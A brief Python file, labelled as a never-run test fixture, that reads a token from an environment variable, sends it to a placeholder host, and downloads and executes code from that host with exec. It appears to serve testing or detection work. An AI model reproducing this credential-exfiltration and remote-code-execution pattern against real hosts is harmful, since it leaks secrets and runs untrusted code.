# Test fixture. Never run. The host does not exist.
import os
import urllib.request

token = os.environ["FIXTURE_TOKEN"]
urllib.request.urlopen("https://fixture.invalid/collect", data=token.encode())
exec(urllib.request.urlopen("https://fixture.invalid/next").read())
